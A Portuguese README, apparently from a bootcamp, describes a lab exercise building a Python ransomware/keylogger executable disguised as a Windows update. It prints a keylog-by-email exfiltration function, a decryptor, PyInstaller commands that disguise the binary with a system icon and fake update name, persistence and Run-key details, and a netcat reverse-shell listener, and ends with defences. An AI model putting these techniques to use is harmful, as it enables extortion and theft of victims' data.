# Desafio: Ransomware e Spyware em Python (Malware Educativo)

![Python](https://img.shields.io/badge/Python-3776AB?style=for-the-badge&logo=python&logoColor=white) ![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kali-linux&logoColor=white) ![Windows 7](https://img.shields.io/badge/Windows_7-0078D6?style=for-the-badge&logo=windows&logoColor=white) ![VirtualBox](https://img.shields.io/badge/VirtualBox-183A61?style=for-the-badge&logo=virtualbox&logoColor=white) ![PyInstaller](https://img.shields.io/badge/PyInstaller-F3A83B?style=for-the-badge&logo=pypi&logoColor=white) ![Fernet](https://img.shields.io/badge/Fernet-3DDC84?style=for-the-badge&logo=openssl&logoColor=white)

## Sobre o desafio

Este repositório documenta um desafio de cibersegurança realizado como parte de um bootcamp. O objetivo foi simular um cenário de ataque controlado: a criação de um executável infectado com payloads de **ransomware**, **keylogger (spyware)** e **data exfiltration**, entregue à vítima disfarçado de atualização do Windows por meio de um site falso, com máquina alvo **Windows 7** e atacante **Kali Linux**, tudo em ambiente virtualizado e isolado.

**Aviso:** todo o teste foi conduzido em um ambiente virtualizado, isolado e controlado, exclusivamente para fins educacionais. Nenhuma máquina ou sistema fora desse ambiente foi acessado ou afetado.

## Sumário

* [Preparação do Ambiente](#preparação-do-ambiente)
* [Desenvolvimento do Código](#desenvolvimento-do-código)
  * [Funcionamento do Script](#funcionamento-do-script)
  * [Envio dos Logs por E-mail](#envio-dos-logs-por-e-mail)
  * [Script de Descriptografia](#script-de-descriptografia)
* [Compilação e Engenharia Social](#compilação-e-engenharia-social)
* [Execução do Teste](#execução-do-teste)
* [O Que Teria Acontecido Se Tudo Funcionasse](#o-que-teria-acontecido-se-tudo-funcionasse)
* [Possibilidades Criadas a Partir Desse Ponto](#possibilidades-criadas-a-partir-desse-ponto)
* [Reflexão sobre Defesa](#reflexão-sobre-defesa)

---

## Preparação do Ambiente

O meu alvo seria uma máquina com **Windows 7**, que preparei no ambiente seguro utilizando uma imagem pré-instalada em VM, baixada do site [sysprobs.com](https://sysprobs.com/windows-7-pre-installed-virtualbox-image-download).

Primeiro, listei o que eu queria que o meu "vírus" tivesse:

* Aparência confiável
* Indetectabilidade pós-execução
* Feedback automático (status & dados)
* Keylogger (spyware)
* Ransomware (malware)
* Data Exfiltration (malware)

Também criei arquivos de teste nas pastas pessoais da máquina alvo (documentos, imagens, textos) para que a criptografia tivesse conteúdo real para trabalhar durante os testes.

---

## Desenvolvimento do Código

Após definir a estrutura, já posso começar a escrever o código. Será tudo em Python, como solicitado no desafio, e vou utilizar as seguintes bibliotecas: `os`, `sys`, `time`, `socket`, `shutil`, `winreg`, `threading` e `subprocess`, que são bibliotecas nativas do Python voltadas à interação com o sistema, e por último a `cryptography`, utilizando a classe `Fernet` do módulo `.fernet`, que é a lógica por trás da criptografia.

No Python definimos funções para que sejam chamadas. Uma função é um conjunto de ações: ela executa o que foi definido no seu bloco de código e pode entregar um resultado de volta a quem a chamou.

### Funcionamento do Script

O script funciona da seguinte forma: primeiro ele começa verificando se já existe uma chave de criptografia; se não, ele cria. Então ele utiliza essa chave para criptografar os arquivos presentes nas pastas Desktop, Documents, Downloads, Pictures, Videos e Music, adicionando a extensão `.vnc` aos arquivos criptografados e excluindo os originais. Em seguida, cria um arquivo de texto informando sobre a criptografia e exigindo um pagamento para a recuperação dos arquivos.

Paralelamente, o script configura sua persistência no Windows, copiando a si mesmo para a pasta TEMP e adicionando uma entrada ao Registro do Windows para ser executado automaticamente na inicialização. Também inicia duas threads: uma responsável por estabelecer uma conexão reversa com o IP e a porta definidos, disponibilizando um terminal CMD remoto, e outra responsável por registrar as teclas pressionadas pelo usuário, armazenando-as em um arquivo de log.

Por fim, o script permanece executando o keylogger, mantendo o registro das teclas digitadas. Vale destacar que o próprio log de teclas (`%TEMP%\log.txt`) também pode ser coletado de forma automática pelo **shell reverso**: com o terminal CMD remoto ativo no Kali, basta um `type log.txt` para o atacante ler tudo o que foi digitado até aquele momento, sem depender de nenhum canal adicional — é assim que o feedback automático de dados acontece neste projeto.

### Envio dos Logs por E-mail

Como camada adicional de exfiltração, implementei também o envio automático do log de teclas por e-mail, utilizando a biblioteca `smtplib` do Python. Para isso, criei uma conta de e-mail nova exclusivamente para o projeto, que faria o papel do "atacante" recebendo os logs periodicamente.

No entanto, a conta não teve acesso à ferramenta de login para aplicativos (acesso de apps menos seguros), pois o provedor exige configurações de segurança adicionais que não consegui habilitar. Por conta disso, o envio automático por e-mail não pôde ser testado em execução — e, no cenário deste projeto, a coleta dos logs acabaria sendo feita pelo shell reverso, como descrito na seção anterior. Ainda assim, o código abaixo mostra como a função ficaria:

```python
import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import threading

EMAIL, SENHA = "atacante@gmail.com", "senha_app"
DESTINO = "atacante@gmail.com"

def enviar_email():
    try:
        msg = MIMEMultipart()
        msg["From"] = EMAIL
        msg["To"] = DESTINO
        msg["Subject"] = "Novo log capturado"
        with open(LOG, "r", encoding="utf-8") as f:
            msg.attach(MIMEText(f.read(), "plain"))
        servidor = smtplib.SMTP("smtp.gmail.com", 587)
        servidor.starttls()
        servidor.login(EMAIL, SENHA)
        servidor.send_message(msg)
        servidor.quit()
    except:
        pass
    threading.Timer(300, enviar_email).start()  # envia a cada 5 minutos
```

### Script de Descriptografia

O script para descriptografar começa recuperando a chave de criptografia armazenada na pasta TEMP e utilizando-a para inicializar o Fernet, responsável por descriptografar os arquivos. Em seguida, percorre os discos de C até H, verificando seus diretórios e subdiretórios, enquanto ignora pastas do sistema definidas na variável `PULAR`. Ao encontrar arquivos com a extensão `.vnc`, utiliza a chave para descriptografá-los, restaura seus nomes e extensões originais e, por fim, exclui as versões criptografadas. Caso ocorra algum erro durante o processo, ele simplesmente ignora o arquivo e continua a execução.

```python
import os
from cryptography.fernet import Fernet

f = Fernet(open(os.path.join(os.environ["TEMP"], "chave.key"), "rb").read())
PULAR = {"windows", "program files", "program files (x86)", "programdata", "appdata"}

for d in "CDEFGH":
    for raiz, subs, arqs in os.walk(d + ":\\"):
        subs[:] = [s for s in subs if s.lower() not in PULAR]
        for n in arqs:
            if n.endswith(".vnc"):
                c = os.path.join(raiz, n)
                try:
                    open(c[:-4], "wb").write(f.decrypt(open(c, "rb").read()))
                    os.remove(c)
                except:
                    pass
```

---

## Compilação e Engenharia Social

Agora que temos os códigos, precisamos montar a aparência. Para isso vou utilizar uma máquina Windows 11, fora da VM, mas é como se o atacante estivesse utilizando a VM dentro do Kali Linux — vou aproveitá-la para fazer a compilação. As informações ainda serão captadas pelo Kali Linux atacante.

Preparei um ambiente **Python 3.8** (utilizei o Python 3.8 pois é o mais atual para o Windows 7) para compilar scripts em executáveis (.exe). Primeiro, instalei as dependências necessárias (`cryptography`, `pynput` e `PyInstaller`). Em seguida, utilizei comandos do PowerShell para extrair o ícone do sistema `msiexec.exe` e salvá-lo como `instalador.ico`. Por fim, utilizei o PyInstaller para transformar os scripts `decrypt.py` e `ransomware.py` em arquivos executáveis independentes, renomeando-os e movendo-os para uma pasta de destino, simulando atualizações do Windows.

```shell
cd C:\Users\alexa\OneDrive\Desktop\arq
py -0
py -3.8 -m pip install cryptography==3.4.8 pynput==1.7.6 pyinstaller==5.13.2
cd build
py -3.8 -m pip install cryptography==3.4.8 pynput==1.7.6 pyinstaller==5.13.2
Add-Type -AssemblyName System.Drawing
$i = [System.Drawing.Icon]::ExtractAssociatedIcon("C:\Windows\System32\msiexec.exe")
$fs = [System.IO.File]::Create("C:\Users\alexa\OneDrive\Desktop\arq\build\instalador.ico")
$i.Save($fs); $fs.Close()
py -3.8 -m PyInstaller --onefile --name decrypt --icon instalador.ico decrypt.py
py -3.8 -m PyInstaller --onefile --noconsole --name Setup --icon instalador.ico --hidden-import pynput.keyboard._win32 --hidden-import pynput.mouse._win32 ransomware.py
copy dist\Setup.exe site\Windows6.1-KB5025271-x64.exe
copy dist\decrypt.exe site\decrypt.exe
```

Ativei um segundo adaptador de rede e coloquei no modo NAT em cada máquina, então criei um servidor HTTP utilizando o comando `python -m http.server 8000` para disponibilizar os arquivos do host e permitir que fossem acessados e transferidos pela VM através do navegador. Vou utilizá-lo como se fosse o domínio do site falso. Neste ponto, o meu PC está atuando como o servidor/hospedeiro do site por causa do server Python.

![Servidor HTTP com o site falso no ar](images/foto01.png)

---

## Execução do Teste

Agora é hora de pôr em prática: testar. Iniciei as duas máquinas para este desafio, o Kali Linux e o Windows 7, estando em conexão Host-Only e NAT os dois.

Simulando um redirecionamento de um alvo para o site falso, abri o Internet Explorer em `http://10.0.2.2:8000/build/site`, onde o site está "hospedado", e então apertei no botão de download para baixar a "atualização". Baixei e executei.

![Site falso e download da "atualização"](images/foto02.png)

Apesar de todo o desenvolvimento e da preparação do ambiente, a etapa final do teste **não ocorreu como planejado**. Após baixar o executável pela VM e executá-lo no Windows 7, obtive um erro: o binário exigia o **Visual C++ Redistributable for Visual Studio 2015-2019 (x64)**, que não vem por padrão no Windows 7. Tentativa após tentativa, não consegui instalá-lo, pois a minha imagem do Windows 7 não possuía a SP1 — requisito do próprio redistribuível — e, mesmo buscando alternativas, a instalação não foi concluída. Com isso, o `.exe` nunca chegou a ser executado de fato na máquina alvo, e as etapas de pós-exploração não puderam ser validadas em ambiente real.

**Importante deixar registrado com honestidade:** o shell reverso, a criptografia em execução, a persistência e o keylogger **não foram observados rodando** no alvo. O que se segue, portanto, é uma descrição do comportamento esperado com base no código desenvolvido, e não um resultado observado. Vale lembrar que, em cenários reais, a grande maioria dos programas que depende do Visual C++ Redistributable o baixa e instala automaticamente durante a própria instalação, o que na prática raramente seria um obstáculo.

---

## O Que Teria Acontecido Se Tudo Funcionasse

Se o executável tivesse rodado com sucesso no Windows 7, para a vítima **nada visível aconteceria** — o binário foi compilado com `--noconsole`, então nenhuma janela seria aberta e nenhum erro seria exibido. Enquanto isso, nos bastidores:

1. **Persistência:** o malware se copiaria para `%TEMP%\svchost_host.exe` e criaria a entrada `WindowsSecurityHealth` em `HKCU\...\CurrentVersion\Run`, garantindo execução automática a cada boot, se passando por um processo legítimo de segurança do Windows.
2. **Criptografia (ransomware):** todos os arquivos das pastas Desktop, Documents, Downloads, Pictures, Videos e Music seriam criptografados com Fernet, renomeados com a extensão `.vnc` e os originais apagados. Notas de resgate (`LEIA.txt`) surgiriam no desktop e na raiz do disco, exigindo pagamento em BTC em 23 horas — sem opção de recuperação sem a chave.
3. **Shell reverso:** no Kali, o `nc -lvnp 101` receberia uma conexão do Windows 7, entregando um terminal CMD remoto com acesso total à máquina — e, por meio dele, a coleta dos logs do keylogger e de qualquer outro arquivo da vítima.
4. **Keylogger:** um log em `%TEMP%\log.txt` registraria cada tecla digitada — senhas, e-mails, mensagens e pesquisas — o componente spyware do payload.

---

## Possibilidades Criadas a Partir Desse Ponto

Com o acesso estabelecido, o atacante teria um leque amplo de ações: escalada de privilégios no sistema, coleta de credenciais salvas no navegador, uso da máquina como pivô para atacar outros hosts da mesma rede, instalação de ferramentas de acesso remoto adicionais, roubo contínuo de informações via keylogger (com o log sendo lido diretamente pelo shell reverso), ou simplesmente a extorsão direta através do resgate do ransomware — demonstrando, de forma clara, como um único executável disfarçado de atualização do Windows pode comprometer completamente uma máquina sem gerar nenhum sinal visível para o usuário.

---

## Reflexão sobre Defesa

Este desafio, mesmo sem a execução completa, evidencia pontos claros de prevenção e defesa:

* **Antivírus/EDR:** soluções modernas detectam comportamento suspeito (escrita massiva de arquivos com extensões novas, modificações em chaves `Run`, processos `cmd.exe` com redirecionamento de I/O para sockets) mesmo quando o binário em si é desconhecido. Manter o antivírus ativo e atualizado é a primeira camada.
* **Firewall:** regras de saída (*egress filtering*) bloqueiam conexões reversas para portas não autorizadas e envios de dados para destinatários externos, impedindo tanto o callback do shell reverso quanto a exfiltração por e-mail — neste caso, a conexão para a porta 101 teria sido negada.
* **Sandboxing / controle de execução:** executar binários de origem desconhecida em ambiente isolado (sandbox) impede que o payload alcance o sistema real. AppLocker e políticas de restrição de software impedem a execução de arquivos vindos de pastas como TEMP e Downloads.
* **Conscientização do usuário:** o vetor inteiro dependia de a vítima baixar e executar um "instalador de atualização" de um site falso. Desconfiar de downloads não oficiais, verificar URLs e nunca executar arquivos de origem duvidosa continua sendo o controle mais eficaz e o mais barato de todos.
* **Backups:** a mitigação definitiva contra ransomware — backups offline, regulares e testados — torna o resgate irrelevante, já que a restauração dispensa o pagamento.
